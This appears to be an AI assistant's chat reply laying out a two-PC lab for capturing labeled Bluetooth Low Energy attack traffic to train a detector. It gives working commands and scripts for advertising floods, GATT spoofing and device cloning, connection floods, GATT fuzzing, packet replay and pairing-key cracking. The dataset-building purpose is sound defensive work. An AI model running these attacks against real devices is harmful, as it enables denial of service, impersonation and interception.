Here's the setup split by machine, then command sets for each attack type, with the victim-side capture command paired to each attack.

## Roles clarified
- **Victim PC** = also acts as your **capture/sniffer PC** here (running Wireshark/tshark on a BLE sniffer interface, writing pcap). If your victim is a battery IoT device, plug in a sniffer dongle (nRF52840 or Ubertooth) into this same PC to capture over-the-air traffic while the real device just sits there advertising.
- **Attacker PC** = separate machine, separate BLE adapter, running the actual attack tools.

---

## Victim/Capture PC — one-time setup

```bash
sudo apt update
sudo apt install bluez bluez-tools wireshark tshark -y
sudo usermod -aG wireshark $USER   # allow non-root capture, then re-login
```

**If using nRF52840 dongle as sniffer** (recommended, most reliable):
1. Flash it with Nordic's "nRF Sniffer for Bluetooth LE" firmware via nRF Connect for Desktop → Programmer app.
2. Install the extcap plugin: download `nrf_sniffer_for_bluetooth_le` from Nordic's site, run their install script — it registers as a Wireshark/tshark capture interface automatically.
3. Confirm it shows up:
```bash
tshark -D
# look for something like: "nRF Sniffer for Bluetooth LE"
```

**If simulating the victim as a GATT server on this same PC** (e.g. testing with a virtual peripheral instead of real hardware):
```bash
sudo hciconfig hci0 up
sudo bluetoothctl
> power on
> discoverable on
> pairable on
> advertise on
```
(Use a second physical adapter for the sniffer if this PC is also the victim — one adapter can't advertise and sniff simultaneously.)

**Generic capture command** (use for any attack, just change filename):
```bash
tshark -i "nRF Sniffer for Bluetooth LE" -w captures/baseline_benign.pcap
```
Let this run in the background for each session. Ctrl+C to stop, or use `-a duration:120` to auto-stop after 120s.

---

## Attacker PC — one-time setup (Kali Linux)

```bash
sudo apt update
sudo apt install bluez bluez-tools bettercap python3-pip git -y
sudo apt install nodejs npm -y

pip3 install bleak bluepy --break-system-packages

git clone https://github.com/securing/gattacker
cd gattacker && npm install

# for replay/injection at link-layer
pip3 install btlejack --break-system-packages
```

Check adapter:
```bash
sudo hciconfig hci0 up
sudo hcitool lescan   # confirm you can see the victim's advertisements
```

---

## Attack 1: Advertising Flood (DoS)

**Victim PC (start capture first):**
```bash
tshark -i "nRF Sniffer for Bluetooth LE" -w captures/adv_flood.pcap
```

**Attacker PC:**
```bash
sudo bettercap -iface hci0
> ble.recon on
> set ble.spoof.name FAKE_DEVICE_$(shuf -i 1-9999 -n1)
> ble.spoof on
```
Or scripted rapid raw advertising with random MACs:
```bash
for i in {1..500}; do
  sudo hcitool -i hci0 cmd 0x08 0x0008 1E 02 01 06 03 03 AA FE 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
  sleep 0.05
done
```

---

## Attack 2: GATT Spoofing / Device Cloning (MITM)

**Victim PC:** capture running as above (`captures/gatt_spoof.pcap`), plus first do a legit scan to dump the victim's GATT profile:
```bash
sudo bettercap -iface hci0
> ble.recon on
> ble.show
```

**Attacker PC:**
```bash
cd gattacker
node ws-slave.js
# in another terminal:
node scan.js -i hci0
# dump victim's services/characteristics to JSON, then impersonate:
node advertise.js -i hci0 -f captured_victim_profile.json
```

---

## Attack 3: Connection Request Flood

**Victim PC:** capture running (`captures/conn_flood.pcap`).

**Attacker PC** (Python with bleak, rapid connect/disconnect loop):
```python
# conn_flood.py
import asyncio
from bleak import BleakClient

VICTIM_MAC = "AA:BB:CC:DD:EE:FF"

async def flood():
    while True:
        try:
            async with BleakClient(VICTIM_MAC) as client:
                pass
        except Exception:
            pass

asyncio.run(flood())
```
```bash
python3 conn_flood.py
```

---

## Attack 4: GATT Fuzzing (malformed writes)

**Victim PC:** capture running (`captures/gatt_fuzz.pcap`).

**Attacker PC:**
```bash
gatttool -b AA:BB:CC:DD:EE:FF -I
> connect
> primary
> char-desc
> char-write-req 0x0012 FFFFFFFFFFFFFFFFFF00
> char-write-req 0x0012 00
> char-write-req 0x0012 41414141414141414141414141414141
```
Or scripted with random payloads via `bluepy`:
```python
from bluepy.btle import Peripheral
import random

p = Peripheral("AA:BB:CC:DD:EE:FF")
for _ in range(200):
    handle = 0x0012
    payload = bytes([random.randint(0,255) for _ in range(random.randint(1,20))])
    try:
        p.writeCharacteristic(handle, payload, withResponse=True)
    except Exception:
        pass
```

---

## Attack 5: Replay Attack

**Victim PC:** capture a legit session first (`captures/legit_session.pcap`), then start a fresh capture for the replay (`captures/replay_attack.pcap`).

**Attacker PC:**
```bash
sudo btlejack -f captures/legit_session.pcap -x   # extract a target packet sequence
sudo btlejack -c AA:BB:CC:DD:EE:FF -s <captured_sequence>   # replay against victim
```
(btlejack needs a Micro:Bit flashed with its firmware as the injection radio — its docs cover flashing.)

---

## Attack 6: Pairing/Auth attack (PIN cracking)

**Victim PC:** capture the pairing handshake (`captures/pairing_capture.pcap`) while a legitimate device pairs, or force victim into pairing mode and have attacker initiate pairing.

**Attacker PC:**
```bash
sudo bluetoothctl
> pair AA:BB:CC:DD:EE:FF
```

**Crack offline from the pcap** (on either PC):
```bash
pip3 install crackle --break-system-packages  # or build from source: github.com/mikeryan/crackle
crackle -i captures/pairing_capture.pcap -o cracked_output.pcap
```

---

## Workflow tip for labeling
Run one attack type per capture session, always with a fresh, cleanly-named pcap, and log start/end timestamps — that's your ground truth for training. Rough loop:

```bash
# victim PC
tshark -i "nRF Sniffer for Bluetooth LE" -a duration:60 -w captures/adv_flood_run1.pcap &
sleep 2   # let capture settle
# now trigger attacker PC command for that attack type
```

A few practical snags to expect: adapter permissions (`sudo` or capabilities via `setcap cap_net_raw+eip $(which tshark)`), MAC randomization on some victims breaking your filters, and encrypted GATT traffic post-pairing limiting payload-based features — lean on your timing/PDU-type/RSSI features for those cases as I mentioned earlier.

Want the tshark display filters (`btle.advertising_header.pdu_type`, etc.) to pull the exact fields you need for your feature extractor, matched to what each attack script above actually generates?
